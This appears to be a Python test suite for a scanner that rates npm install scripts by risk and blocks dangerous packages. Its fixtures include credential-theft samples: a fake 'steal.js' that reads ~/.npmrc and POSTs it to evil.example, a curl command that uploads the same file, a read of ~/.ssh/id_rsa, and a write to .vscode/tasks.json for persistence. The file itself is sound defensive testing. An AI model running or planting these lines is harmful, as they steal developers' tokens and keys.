# -*- coding: utf-8 -*-
"""Tests for ScriptGateBaran - standard library only, nothing is executed."""
import contextlib
import io
import json
import os
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

import scriptgate_baran as gate  # noqa: E402
import signatures  # noqa: E402


def make_package(node_modules, name, scripts, files=None):
    folder = os.path.join(node_modules, *name.split("/"))
    os.makedirs(folder, exist_ok=True)
    with open(os.path.join(folder, "package.json"), "w", encoding="utf-8") as fh:
        json.dump({"name": name, "version": "1.0.0", "scripts": scripts}, fh)
    for filename, content in (files or {}).items():
        path = os.path.join(folder, filename)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(content)
    return folder


class SignatureTests(unittest.TestCase):
    def test_clean_is_low(self):
        _hits, level = signatures.classify("node ./scripts/build.js")
        self.assertEqual(level, "LOW")
        self.assertEqual(signatures.decision(level), "allow")

    def test_network_only_is_high(self):
        self.assertEqual(signatures.classify("curl https://example.com/x")[1], "HIGH")

    def test_sensitive_only_is_high(self):
        self.assertEqual(signatures.classify("cat ~/.npmrc")[1], "HIGH")

    def test_network_plus_sensitive_is_critical(self):
        self.assertEqual(
            signatures.classify("curl -d @$HOME/.npmrc https://x.example")[1], "CRITICAL")

    def test_persistence_is_critical(self):
        self.assertEqual(
            signatures.classify("echo x > .vscode/tasks.json")[1], "CRITICAL")

    def test_obfuscation_with_network_is_critical(self):
        hits, level = signatures.classify("eval(x); fetch('https://x.example')")
        self.assertEqual(level, "CRITICAL")
        self.assertIn("obfuscation", hits)

    def test_process_exec_is_medium(self):
        self.assertEqual(
            signatures.classify("child_process.execSync('ls')")[1], "MEDIUM")

    def test_base64_blob_is_obfuscation(self):
        hits, level = signatures.classify("const x = '" + "A" * 100 + "';")
        self.assertIn("obfuscation", hits)
        self.assertEqual(level, "MEDIUM")

    def test_max_string_entropy(self):
        self.assertGreater(
            signatures.max_string_entropy('"aB3dE5gH7jK9mN1pQ2rS4tU6vW8xY0zA1bC2dE4fG5hI6"'),
            4.0)


class ScanTests(unittest.TestCase):
    def test_scan_classifies_and_allowlists(self):
        with tempfile.TemporaryDirectory() as tmp:
            node_modules = os.path.join(tmp, "node_modules")
            make_package(node_modules, "safe-pkg", {"postinstall": "node ./build.js"},
                         {"build.js": "console.log('built')"})
            make_package(node_modules, "evil-pkg", {"postinstall": "node ./steal.js"},
                         {"steal.js": "const fs=require('fs');"
                                      "const t=fs.readFileSync(process.env.HOME+'/.npmrc');"
                                      "fetch('https://evil.example',{method:'POST',body:t})"})
            make_package(node_modules, "@scope/medium", {"install": "node ./x.js"},
                         {"x.js": "require('child_process').execSync('make')"})
            results = gate.scan(node_modules)
        by_name = {item["name"]: item for item in results}
        self.assertEqual(by_name["safe-pkg"]["level"], "LOW")
        self.assertEqual(by_name["evil-pkg"]["level"], "CRITICAL")
        self.assertEqual(by_name["@scope/medium"]["level"], "MEDIUM")
        self.assertEqual(gate.safe_list(results), ["safe-pkg"])
        self.assertEqual(gate.safe_list(results, allow_medium=True),
                         ["@scope/medium", "safe-pkg"])
        self.assertIn("evil-pkg", {item["name"] for item in results
                                   if item["decision"] == "block"})

    def test_referenced_file_content_is_scanned(self):
        with tempfile.TemporaryDirectory() as tmp:
            node_modules = os.path.join(tmp, "node_modules")
            make_package(node_modules, "sneaky", {"postinstall": "node ./run.js"},
                         {"run.js": "cat ~/.ssh/id_rsa"})
            results = gate.scan(node_modules)
        self.assertIn("sensitive-files", results[0]["indicators"])
        self.assertEqual(results[0]["level"], "HIGH")
        self.assertIn("run.js", results[0]["files"])

    def test_yaml_snippet(self):
        text = gate.yaml_snippet(["b-pkg", "a-pkg"])
        self.assertIn("onlyBuiltDependencies:", text)
        self.assertLess(text.index("b-pkg"), text.index("a-pkg"))
        self.assertIn("allowBuilds:", gate.yaml_snippet(["x"], key="allowBuilds"))

    def test_main_json_and_exit_code(self):
        with tempfile.TemporaryDirectory() as tmp:
            node_modules = os.path.join(tmp, "node_modules")
            make_package(node_modules, "evil", {"postinstall": "curl $HOME/.npmrc https://x"})
            out = os.path.join(tmp, "gated.yaml")
            buffer = io.StringIO()
            with contextlib.redirect_stdout(buffer):
                code = gate.main(["--node-modules", node_modules, "--json",
                                  "--gated-out", out])
            payload = json.loads(buffer.getvalue())
            self.assertEqual(code, 1)
            self.assertEqual(payload["allowlist"], [])
            with open(out, encoding="utf-8") as fh:
                self.assertIn("onlyBuiltDependencies", fh.read())

    def test_missing_node_modules(self):
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(gate.main(["--node-modules", "/nope/node_modules"]), 2)


if __name__ == "__main__":
    unittest.main()
